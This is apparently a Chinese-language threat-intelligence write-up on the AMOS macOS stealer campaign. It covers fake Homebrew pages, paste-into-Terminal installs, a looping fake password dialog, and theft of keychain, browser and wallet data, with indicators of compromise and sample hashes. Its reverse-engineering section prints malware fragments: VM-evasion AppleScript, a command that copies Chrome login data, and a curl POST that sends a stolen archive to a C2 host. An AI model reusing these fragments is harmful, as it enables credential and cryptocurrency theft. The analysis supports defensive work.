# [事件] Atomic_macOS_Stealer_AMOS搜索广告假Homebrew与死循环系统密码框窃密

* **攻击类型**：macOS 信息窃密器与终端复制粘贴 / 假系统密码框诱导（恶意搜索广告、盗版软件站与假 Homebrew/开发工具页面诱导终端执行混淆命令绕过 Gatekeeper → `osascript` 死循环假系统密码框 + `dscl` 活体验密 → 钥匙串/浏览器/钱包/备忘录窃密与 `LaunchDaemons` 持久化）
* **活跃时间与地区**：2024 年 4 月起在 Telegram 公开推广（地下月租约 $3,000 美元）；2025 年 5 月起 Hunt.io 全网测绘捕获 **超过 85 个** 复用同一 Base64 安装指令模板的钓鱼域名（其关联基础设施 IP `93.152.230[.]79` 自 2023 年 9 月起持续活跃，2025 年 6 月起扩展至 `195.82.147[.]38`）；2025 年 9 月 Trend Micro MDR 披露威胁组织 `Water Daruanak` 借破解站 `haxmac[.]cc` 投递 AMOS；Unit 42 追踪持续活跃至 2026 年 7–9 月（2026 年 8 月 5 日复现感染链） · 全球范围针对 macOS 开发者、普通 Mac 用户及加密货币资产持有者。
* **涉事软件与样本**：
  * **伪装软件与钓鱼主题**：`Homebrew`（`homebrewclubs[.]org`、`homebrewfaq[.]org`、`homebrewonline[.]org`、`homebrewupdate[.]org`）、`TradingView`（`tradingviewen[.]com`）、`LogMeIn`（`logmeln[.]com`、`logmeeine[.]com`）、`CleanMyMac`（经盗版站 `haxmac[.]cc` 跳转分发）、`Phantom`（`sites-phantom[.]com`）、`Filmora`（`filmoraus[.]com`）、`macOS toolkit`（`getmacouscloud[.]com`）、`Zoom` 录屏助手等
  * **恶意家族与威胁组织**：`Atomic macOS Stealer`（`AMOS` / `AtomicStealer`，Trend Micro 检出名 `Trojan.MacOS.Amos.PFH`，关联组织 `Water Daruanak`）；同源基础设施并行投递 `Odyssey Stealer`
  * **跳转域名、脚本投递与 DMG 载体**：
    * 临时跳转域名：`dtxxbz1jq070725p93[.]cfd`、`goipbp9080425d4[.]cfd`、`im9ov070725iqu[.]cfd`、`jey90080425s[.]cfd`、`riv4d3dsr17042596[.]cfd`、`x5vw0y8h70804254[.]cfd`
    * 落地与脚本域名：`ekochist[.]com`、`misshon[.]com`（`.dmg` 安装包 `Installer_v.3.89.dmg`、`Installer_v.7.26.dmg`、`Installer_v.2.13.dmg`）、`toutentris[.]com`、`goatramz[.]com`（`/get4/install.sh`、`/get4/update`）、`letrucvert[.]com`（`/get8/install.sh`）、`bonoud[.]com`（`/get3/install.sh`、`/get6/update`）、`ferncore13[.]com`（`/curl/608e70d1...`、`/m1/update`）、`grove-89[.]com`（`/api/metrics/run?event=pasted`）
  * **C2 与外传基础设施**：`161.35.146[.]120`（Unit 42 2026-08-05）、`188.166.78[.]138`（Unit 42 2026-07-31）、`hxxps://sivvino[.]com/contact`、`http://45.94.47.143/contact`、`93.152.230[.]79`（注册人名 `Shereverov Marat Ahmedovich`）、`195.82.147[.]38`（共用 `trading.example.com` SSL 证书）、`hxxp://172[.]94[.]9[.]250`（2026-03 本地实样）
  * **Unit 42 披露 SHA-256（5 个）**：`71781ad8adefb499aee9bcbe1a166e69ccc37a47066682f617d65c76d8cde88c`（初始 Zsh 脚本）、`7ea6ff8b12c59aaae1ab6f4f5a57045dad5a8127954f3ffd3d1c154d40d7ca3a`（二阶段 Zsh 脚本）、`a598fcdcd49247312861ff90c16cb4a5d49fede6072e30e7416dd276668fa2a9`（`/tmp/helper` 安装器）、`6bfcdb4920383375b7e519918df7eb4db751b974b5571a15ce66b82478012620`（`AccountsHelper`）、`4504006d1911057be42435d4625f03d83c4d0b7b6898d14beb9cdeba6cf667b9`（`mdworker_shared`）
  * **高危权限与系统机制**：终端执行绕过 Gatekeeper、`xattr -c` 清除隔离属性、Finder/Desktop/Documents/Notes TCC 访问授权、`osascript` 死循环假系统密码弹窗、`dscl . -authonly` 本地验密、`sudo /bin/zsh` 提权尝试、`LaunchDaemons` 持久化
  * **关联本地下载实样（共 4 个）**：
    * `AMOS_BrewImageTool_82a92b07`：SHA-256 `82a92b07c2ee9285fe7b11aae8f0fed1a2f954f371b748a8d05282e31002bf99`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_82a92b07c2ee_82a92b07c2ee9285fe7b11aae8f0fed1a2f954f371b748a8d05282e31002bf99.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_82a92b07c2ee9285.macho`）
    * `AmosStealer_zoom.scpt_38032790`：SHA-256 `3803279044bccd2aaa4ce2d71960ef60e5fa99ff159975cc506096ee2fec4218`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AtomicStealer_(AMOS)_3803279044bc_3803279044bccd2aaa4ce2d71960ef60e5fa99ff159975cc506096ee2fec4218.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AtomicStealer_(AMOS)_3803279044bccd2a.scpt`）
    * `macOS_AppleScript_20Digit_Polymorphic_PwdModal_202603_2b528e87`（`xxx59361.zip`）：SHA-256 `2b528e876b772217e575288ce2757183feb05735731efeaa70904fbededeed1f`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS-MacSync-AppleScript_2b528e876b77_2b528e876b772217e575288ce2757183feb05735731efeaa70904fbededeed1f.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS-MacSync-AppleScript_2b528e876b772217.zip`）
    * `macOS_AppleScript_SingleButton_Helper_PwdModal_Plain_202603_91bd5c7c`（`xxx89413.zip`）：SHA-256 `91bd5c7ce5da1747e2983a8addb4ffe8c015cc1d80f904a76c861e487e3c64fc`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS-MacSync-AppleScript_91bd5c7ce5da_91bd5c7ce5da1747e2983a8addb4ffe8c015cc1d80f904a76c861e487e3c64fc.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS-MacSync-AppleScript_91bd5c7ce5da1747.zip`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假 Homebrew / 盗版破解站与 GitHub 风安装页截流

* **行为序列与强迫交互**：
  1. **品牌仿冒与搜索引擎/广告截流**：攻击者批量搭建高仿 `Homebrew`（如 `homebrewonline[.]org`、`homebrewupdate[.]org`）、`TradingView`、`LogMeIn` 下载站，或借助盗版软件站 `haxmac[.]cc`（例如用户搜索下载 `CleanMyMac` 并点击 `"Download Now"`）经由轮换跳转域名（`im9ov070725iqu[.]cfd` 等，按受害者 OS 分流）重定向至 AMOS 落地页。
  2. **双路并行的下载/安装伪装页**：落地页常仿照 GitHub 风格排版，顶部醒目标注 `"Download for macOS"` 或 `"macOS toolkit"` 并配以伪造 `"Verified"` / `"Verified Publisher"` 认证徽章及演示视频；页面同时提供两条诱骗路径：
     * **方式 1（DMG 投递）**：引导点击 `"Download for MacOS"` 下载随机版本号命名的 `.dmg` 安装镜像（如 `Installer_v.2.13.dmg`），内附右键绕过 Gatekeeper 指引；
     * **方式 2（终端复制粘贴）**：展示 `"Quick setup"` / `"Single command — paste into Terminal"` 命令框及 `"Copy"` 按钮，点击 `"Copy"` 后页面 JavaScript 静默把 Base64 编码的 `curl` 命令写入剪贴板（同时禁用代码框文本选中与右键菜单防查验，并向 `notify.php` 回传点击遥测）。
* **真实诱骗原话 / 界面文案**：

> **【GitHub 风假 `macOS toolkit` 落地页原话（Unit 42 实景截图 `getmacouscloud[.]com`）】**
> * `"macOS toolkit [Verified]"`（macOS 工具包 [已认证]）
> * `"Quick setup · Single command — paste into Terminal"`（快速安装 · 单条命令 — 粘贴至终端）
> * `"Terminal guide · Launch Terminal: 1. Press Command (⌘) + Space -> Spotlight  2. Type \"Terminal\" -> press Return · Installation: 1. Copy the command from the field above  2. Paste into Terminal -> press Return  3. Enter password if prompted"`（终端指南 · 启动终端：1. 按 Command (⌘) + Space -> 聚焦搜索 2. 输入 "Terminal" -> 按回车 · 安装：1. 复制上方输入框中的命令 2. 粘贴至终端 -> 按回车 3. 如有提示请输入密码）
>
> **【假 Homebrew / GitHub 风下载页原话（Hunt.io & Trend Micro 报告）】**
> * `"Download for macOS"`（macOS 版下载）配伪造 `"Verified Publisher"`（已验证发布者）徽章与 `"Copy"` 按钮。

![阶段 1 实景（报告原图）：Unit 42 捕获的 getmacouscloud.com 仿 GitHub 风格“macOS toolkit (Verified)”诱导终端粘贴页](../../../../assets/report_screenshots/p2_cred/unit42-paloaltonetworks--d854f2bf8d_bcc38e5d.png)

#### 阶段 2：终端粘贴执行绕过 Gatekeeper 与二阶段载荷拉取

* **行为序列与强迫交互**：
  1. 在较新的 macOS Sequoia（15.5/15.6）环境中，未公证的恶意 `.dmg` 会被系统 Gatekeeper 直接拦截（即便用户尝试点击 `"Open Anyway"` 仍提示可能包含恶意软件而阻断）；因此攻击者主推方式 2，诱导受害者主动在 `Terminal` 中按 `Cmd + V` 回车执行剪贴板内的 `curl` 命令。
  2. 该命令从远端服务器（如 `bonoud[.]com/get3/install.sh`、`goatramz[.]com/get4/install.sh`、`letrucvert[.]com/get8/install.sh` 或 `ferncore13[.]com/curl/...`）拉取初始脚本并执行：
     * 在 Hunt.io 案例中，脚本下载 `/tmp/update` 后立即运行 `xattr -c /tmp/update; chmod +x /tmp/update; /tmp/update` 清除 macOS 隔离属性绕过 Gatekeeper 检查，随后经 `/bin/sh -> /bin/bash -> sudo /bin/zsh` 多层解释器链运行并尝试提权。
     * 在 Unit 42 2026 年 8 月实测案例中，初始 Zsh 脚本内嵌经 Base64 与 GZIP 压缩的二阶段 Zsh 脚本，解压后向 `grove-89[.]com/api/metrics/run?event=pasted` 上报执行遥测，再拉取通用胖二进制安装器 `/tmp/helper` 及后续持久化载荷。
     * 在 Trend Micro 案例中，脚本在下载 `/tmp/update`（AppleScript）后立即自动关闭 `Terminal` 窗口（或如 `zoom.scpt` 实样先隐藏 `Terminal` 窗口），消除受害者对命令行的警觉。
  3. 在进入窃密前，AppleScript/Zsh 通过 `osascript` 调用 `system_profiler SPMemoryDataType` 与 `SPHardwareDataType` 检测 `"QEMU"`、`"VMware"`、`"KVM"`、`"Chip: Unknown"`、`"Intel Core 2"` 或特定分析硬件序列号，命中则以退出码 `100` 终止逃避沙箱。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增话术（主要由受害者执行阶段 1 复制的命令触发）。

![阶段 2 实景（报告原图）：Unit 42 披露的初始 Zsh 脚本内嵌 Base64 与 GZIP 压缩二阶段载荷结构](../../../../assets/report_screenshots/p2_cred/unit42-paloaltonetworks--d854f2bf8d_3a0db657.png)

#### 阶段 3：高仿系统设置死循环假密码框与 TCC 权限连环索要

* **行为序列与强迫交互**：
  1. **死循环假系统密码框（`osascript` + `dscl` 活体验密）**：`Terminal` 窗口隐藏或关闭后，页面或脚本立即在屏幕中央弹出高仿 macOS `"System Preferences"` 或 `"Application wants to install helper"` 模态密码框（带有系统警告/挂锁图标与 `with hidden answer` 圆点输入掩码）。Trend Micro 明确记录：“在输入正确密码前，该对话框无法关闭”；Unit 42 案例也证实感染脚本在继续前首先强制弹出管理员密码输入框。
  2. **本地实样实证的强制交互设计**：
     * **无退出通道**：本地实样 `91bd5c7c`（`xxx89413`）显式将按钮设为单按钮 `buttons {"Continue"} default button "Continue"` 并剥离 `"Cancel"` 键，且配置 `giving up after 150`（150 秒无操作自动超时后由循环立刻重新拉起前台）；
     * **真伪活体验密循环**：实样调用 `dscl . authonly` 实时核验用户输入口令，若留空或输入假密码则立即 0 延迟重弹，迫使受害者交出真实开机管理员密码并将明文口令写入本地隐藏文件（如 `.pass`）。
  3. **连环诱导 TCC 隐私权限**：拿到密码后，Unit 42 与 Trend Micro 均记录到 `Terminal` 进程接连弹出 macOS 原生隐私授权提示框，诱导受害者点击 `"Allow"`，一次性放行控制 `Finder`、`Notes`（Apple 备忘录）以及访问 `Desktop`（桌面）和 `Documents`（文稿）文件夹的权限；一旦点击 `"Allow"`，弹窗不再出现，恶意窃密脚本全面接管主机。
* **真实诱骗原话 / 界面文案**：

> **【本地实样 `xxx89413`（`91bd5c7c`）与 `xxx59361`（`2b528e87`）假密码框原话（字节实测）】**
> * 弹窗标题：`"Application wants to install helper"`（应用程序想要安装辅助工具）
> * 弹窗正文：`"Required Application Helper. Please enter device password to continue."`（需要应用程序助手。请输入设备密码以继续。）
> * 唯一按钮：`"Continue"`（继续）

#### 阶段 4：全量凭据/钱包收割、外传与 `LaunchDaemons` 持久化控守

* **行为序列与强迫交互**：
  1. **跨浏览器与钱包/应用全面扫荡**：
     * 窃取系统钥匙串（`/Library/Keychains/login.keychain-db`，并通过 `security find-generic-password -ga "Chrome"` 提取主密钥）；
     * 复制 Chrome、Firefox、Edge、Opera、Brave、Chromium、Vivaldi、Arc、Safari 的 `Login Data`、Cookies 与自动填充数据；
     * 横扫桌面加密货币钱包（Trend Micro 与本地实样命中 Binance、TonKeeper、Electrum、Exodus、Wasabi、Sparrow、Atomic、MetaMask 扩展等 14 类钱包）、`Telegram Data`、OpenVPN 配置、Apple Notes、SSH/云凭证（`aws`、`docker`、`filezilla`、`gcloud`、`zsh_history`）以及桌面/文稿/下载目录中的 `.txt`、`.pdf`、`.docx`、`.json`、`.db`、`.wallet`、`.key` 文件。
  2. **打包外传 C2**：所有数据汇集于 `/tmp` 下随机目录并压缩为 `/tmp/out.zip`，通过 `curl -X POST` 携带自定义校验头（`user`、`BuildID`、`cl`、`cn`）外传至 `hxxps://sivvino[.]com/contact`、`http://45.94.47.143/contact`、`161.35.146[.]120`（按 `stage=boot`、`init_session`、`messengers`、`credentials`、`browsers`、`wallets`、`resolve_auth`、`local_data` 分阶段上报）或 `hxxp://172[.]94[.]9[.]250`。
  3. **持久化驻留与抗干扰**：通过 `/Library/LaunchDaemons/com.finder.helper.plist`（或 `/tmp/starter` 写入 `/Library/Application Support/.com.apple.accountsd/.service` 与 `.com.apple.metadata.mds/.mdworker`）在后台以无限循环 `.agent` 脚本常驻拉起隐藏二进制（`.helper`、`AccountsHelper`、`mdworker_shared`）；部分变种还执行 `launchctl kill SIGTERM` 强杀 Microsoft OneDrive 同步进程以阻断云端备份与异常察觉。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的界面文案。

---

### 真实样本静态逆向与代码对抗特征

1. **虚拟机与沙箱反制 AppleScript（Trend Micro 2025 捕获 `/tmp/update` 片段）**：
   ```applescript
   set memData to do shell script "system_profiler SPMemoryDataType"
   set hardwareData to do shell script "system_profiler SPHardwareDataType"
   if memData contains "QEMU" or memData contains "VMware" or memData contains "KVM" or hardwareData contains "Z31FHXYQ0J" or hardwareData contains "C07T508TG1J2" or hardwareData contains "C02TM2ZBHX87" or hardwareData contains "Chip: Unknown" or hardwareData contains "Intel Core 2" then
       set exitCode to 100
   else
       set exitCode to 0
   end if
   do shell script "exit " & exitCode
   ```
2. **数据收集与 `curl` 外传特征（Trend Micro MDR 遥测命令实录）**：
   ```bash
   sh -c cat '/Users/<user>/Library/Application Support/Google/Chrome/Default/Login Data' > '/tmp/1552/Chromium/Chrome_Default/Login Data'
   curl -X POST -H user: <b64> -H BuildID: <b64> -H cl: 0 -H cn: 0 -F file=@/tmp/out.zip hxxps://sivvino[.]com/contact
   ```
3. **关联本地 4 个实样静态字节级取证特征**：
   * **`AMOS_BrewImageTool_82a92b07`（SHA-256 `82a92b07c2ee9285fe7b11aae8f0fed1a2f954f371b748a8d05282e31002bf99`）**：`5,316,992` 字节 `Mach-O Universal Fat`（magic `cafebabe00000002`，`x86_64` + `arm64`，`ncmds=20`），使用 UPX 加壳（`UPX_PACKED`）剥离全部 API 符号与字符串；`code_sig.signing_id` 伪装为 Homebrew 服务命名格式 `brew.mxcl.image_tool`（`adhoc=true`）。
   * **`macOS_AppleScript_SingleButton_Helper_PwdModal_Plain_202603_91bd5c7c`（SHA-256 `91bd5c7ce5da1747e2983a8addb4ffe8c015cc1d80f904a76c861e487e3c64fc`）**：归档 `xxx89413.zip`（`7,626` 字节）解包得 `16,590` 字节明文 AppleScript `xxx89413`，字节实证包含：
     * `display dialog "Required Application Helper. Please enter device password to continue." default answer "" with hidden`（标题 `"Application wants to install helper"`、按钮 `{"Continue"}`、`giving up after 150`）；
     * `dscl . authonly`（配合 `quoted form of username/password_entered` 活体验密）、`security find-generic-password -ga "Chrome"`、`login[.]keychain-db`；
     * 枚举 Chrome/Brave/Edge/Vivaldi/Opera/Arc 及 Electrum/Exodus/Wasabi/Sparrow 钱包，并向 `hxxp://172[.]94[.]9[.]250` 发起 `curl -X POST` 外传。
   * **`macOS_AppleScript_20Digit_Polymorphic_PwdModal_202603_2b528e87`（SHA-256 `2b528e876b772217e575288ce2757183feb05735731efeaa70904fbededeed1f`）**：同日投递的归档 `xxx59361.zip`（`15,635` 字节），解包得 `50,837` 字节脚本 `xxx59361`（体积膨胀约 3.25 倍，magic `osas`）；全量函数与变量名替换为 20 字符随机标识符（如 `f9045185332467140346(p5325454419505810765)`）配合 `run script "" & return & ...` 拼接执行，字节明文保留 `display dialog "Required App...`、`security ... find-generic-password -ga "Chrome"`、`webextension@metamask[.]io`、Safari `Cookies:`/`Form Values`、`/Library/LaunchDaemons/...plist` 及硬编码外联地址 `hxxp://172[.]94[.]9[.]250`。
   * **`AmosStealer_zoom.scpt_38032790`（SHA-256 `3803279044bccd2aaa4ce2d71960ef60e5fa99ff159975cc506096ee2fec4218`）**：`17,940` 字节明文 AppleScript（文件头 8 字节 magic `73 65 74 20 72 65 6c 65`，即 `"set rele"`），开头设置 `set release to true`、`set filegrabbers to true` 并先执行 `tell window 1 of application "Terminal" to set visible to false` 隐藏终端窗口，随后通过 `/usr/bin/mdls -name kMDItemFSSize -raw`、`mkdir -p`、`cat` 及递归目录函数 `FileName`/`BeforeFileName`/`isDirectory` 搜集系统凭据与桌面资产。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Palo Alto Unit 42: Atomic macOS (AMOS) Stealer Activity Tracking (2026)](https://unit42.paloaltonetworks.com/atomic-macos-amos-stealer-activity)
  * [Hunt.io: Odyssey Stealer & AMOS Hit macOS Developers with Fake Homebrew Sites](https://hunt.io/blog/macos-odyssey-amos-malware-campaign)
  * [Trend Micro: MDR Analysis of the AMOS Stealer Campaign (2025)](https://www.trendmicro.com/ja_jp/research/25/i/an-mdr-analysis-of-the-amos-stealer-campaign.html)
* **真实下载样本**：
  * AMOS_BrewImageTool（SHA-256：`82a92b07c2ee9285fe7b11aae8f0fed1a2f954f371b748a8d05282e31002bf99`，来源池：`live_malwarebazaar`） — 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS_82a92b07c2ee_82a92b07c2ee9285fe7b11aae8f0fed1a2f954f371b748a8d05282e31002bf99.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS_82a92b07c2ee9285.macho`
  * [MalwareBazaar: AmosStealer (`zoom.scpt`) (`3803279044bccd2aaa4ce2d71960ef60e5fa99ff159975cc506096ee2fec4218`)](https://bazaar.abuse.ch/sample/3803279044bccd2aaa4ce2d71960ef60e5fa99ff159975cc506096ee2fec4218/) — 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AtomicStealer_(AMOS)_3803279044bc_3803279044bccd2aaa4ce2d71960ef60e5fa99ff159975cc506096ee2fec4218.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AtomicStealer_(AMOS)_3803279044bccd2a.scpt`
  * AMOS-MacSync-AppleScript（`xxx59361.zip`，SHA-256：`2b528e876b772217e575288ce2757183feb05735731efeaa70904fbededeed1f`，来源池：`local_malwarebazaar_mac`） — 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS-MacSync-AppleScript_2b528e876b77_2b528e876b772217e575288ce2757183feb05735731efeaa70904fbededeed1f.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS-MacSync-AppleScript_2b528e876b772217.zip`
  * AMOS-MacSync-AppleScript（`xxx89413.zip`，SHA-256：`91bd5c7ce5da1747e2983a8addb4ffe8c015cc1d80f904a76c861e487e3c64fc`，来源池：`local_malwarebazaar_mac`） — 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AMOS-MacSync-AppleScript_91bd5c7ce5da_91bd5c7ce5da1747e2983a8addb4ffe8c015cc1d80f904a76c861e487e3c64fc.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/AMOS-MacSync-AppleScript_91bd5c7ce5da1747.zip`
